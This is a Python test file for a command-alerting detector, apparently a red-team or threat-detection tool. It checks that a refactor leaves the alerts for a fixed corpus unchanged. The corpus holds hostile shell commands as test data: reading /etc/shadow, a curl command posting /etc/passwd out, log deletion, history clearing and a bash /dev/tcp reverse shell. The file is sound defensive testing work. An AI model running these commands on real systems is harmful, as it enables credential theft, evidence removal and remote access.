"""Refactor invariant: end-to-end golden differential.

Scaffold for the future contracts+evaluator-core refactor PR. The flow:

  1. Pre-refactor (today, on main): the harness generates a "before"
     fixture by running the curated corpus through `evaluate()` and
     dumping alerts to tests/fixtures/golden_output/before.jsonl.
  2. Post-refactor: the same corpus is re-run; the agent compares
     post-output to before-output. Fields listed under MAY_CHANGE are
     allowed to differ; everything else must be byte-identical.

This file ships:
  - `regenerate_golden()` — a helper script-like function any agent can
    call to refresh the golden.
  - `test_golden_matches()` — the differential. SKIPPED today because
    the golden hasn't been regenerated; activates the moment a refactor
    produces a new run.

The key design constraint: this test treats `evaluate()` as the unit under
test. After the refactor, `evaluate()` should still return the same alerts
for the same input — that is the whole point of the refactor preserving
behavior.
"""

from __future__ import annotations

import importlib
import json
import os
import shutil
from pathlib import Path

import pytest

pytestmark = pytest.mark.refactor_invariant

REPO_ROOT = Path(__file__).resolve().parents[2]
GOLDEN_DIR = REPO_ROOT / "tests" / "fixtures" / "golden_output"
GOLDEN_FILE = GOLDEN_DIR / "evaluator_alerts.jsonl"

# Curated corpus — small, diverse, deterministic.
CORPUS = [
    "cat /etc/shadow",
    "curl -d @/etc/passwd http://example.invalid",
    "git status",
    "ls -la /tmp",
    "rm /var/log/auth.log",
    "trap - DEBUG",
    "echo benign",
    "find / -name '*.password*'",
    "history -c",
    "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
]

# Fields that may change across refactors — the rest must match exactly.
MAY_CHANGE = {"ts"}


def _normalize(alert: dict) -> dict:
    return {k: v for k, v in alert.items() if k not in MAY_CHANGE}


def _run_corpus():
    import rtt.evaluate as ev

    importlib.reload(ev)
    out = []
    for cmd in CORPUS:
        out.append({"cmd": cmd, "alerts": [_normalize(a) for a in ev.evaluate(cmd, session_id="golden")]})
    return out


def regenerate_golden(monkeypatch_env=True):
    """Refresh the golden fixture. Call from a one-off script when the
    canonical alerts intentionally change (new rule, fixed FP, etc.).
    """
    repo_root = REPO_ROOT
    tmp = Path("/tmp/rtt-golden-regen")
    if tmp.exists():
        shutil.rmtree(tmp)
    fake = tmp / "rtt_home"
    (fake / "logs").mkdir(parents=True)
    (fake / "rules").mkdir(parents=True)
    (fake / "sigma_rules").mkdir(parents=True)
    for f in (repo_root / "rules").glob("*.yaml"):
        shutil.copy(f, fake / "rules" / f.name)
    sigma_src = repo_root / "sigma_rules"
    if sigma_src.exists():
        shutil.copytree(sigma_src, fake / "sigma_rules", dirs_exist_ok=True)
    if monkeypatch_env:
        os.environ["RTT_RULES_DIR"] = str(fake / "rules")
        os.environ["RTT_SIGMA_DIR"] = str(fake / "sigma_rules")
        os.environ["RTT_LOGS_DIR"] = str(fake / "logs")
    runs = _run_corpus()
    GOLDEN_DIR.mkdir(parents=True, exist_ok=True)
    with GOLDEN_FILE.open("w") as f:
        for r in runs:
            f.write(json.dumps(r, ensure_ascii=False, sort_keys=True) + "\n")


@pytest.fixture
def hermetic_env(tmp_path, monkeypatch):
    fake = tmp_path / "rtt_home"
    (fake / "logs").mkdir(parents=True)
    (fake / "rules").mkdir(parents=True)
    (fake / "sigma_rules").mkdir(parents=True)
    for f in (REPO_ROOT / "rules").glob("*.yaml"):
        shutil.copy(f, fake / "rules" / f.name)
    sigma_src = REPO_ROOT / "sigma_rules"
    if sigma_src.exists():
        shutil.copytree(sigma_src, fake / "sigma_rules", dirs_exist_ok=True)
    monkeypatch.setenv("RTT_RULES_DIR", str(fake / "rules"))
    monkeypatch.setenv("RTT_SIGMA_DIR", str(fake / "sigma_rules"))
    monkeypatch.setenv("RTT_LOGS_DIR", str(fake / "logs"))


def test_golden_matches(hermetic_env):
    """Refactor differential. SKIPS until a golden is committed."""
    if not GOLDEN_FILE.exists():
        pytest.skip(
            f"Golden {GOLDEN_FILE.relative_to(REPO_ROOT)} not committed. "
            "Run `python -c \"from tests.refactor_invariants.test_refactor_differential "
            "import regenerate_golden; regenerate_golden()\"` to seed it before "
            "starting a refactor."
        )

    expected = [json.loads(l) for l in GOLDEN_FILE.read_text().splitlines() if l.strip()]
    actual = _run_corpus()

    assert len(actual) == len(expected), (
        f"Corpus size mismatch: golden={len(expected)} actual={len(actual)}"
    )
    diffs = []
    for exp, act in zip(expected, actual):
        if exp != act:
            diffs.append((exp.get("cmd"), exp, act))
    assert not diffs, (
        f"{len(diffs)} corpus entries diverged from golden:\n  "
        + "\n  ".join(f"{cmd}\n    expected: {e}\n    actual:   {a}" for cmd, e, a in diffs[:5])
    )
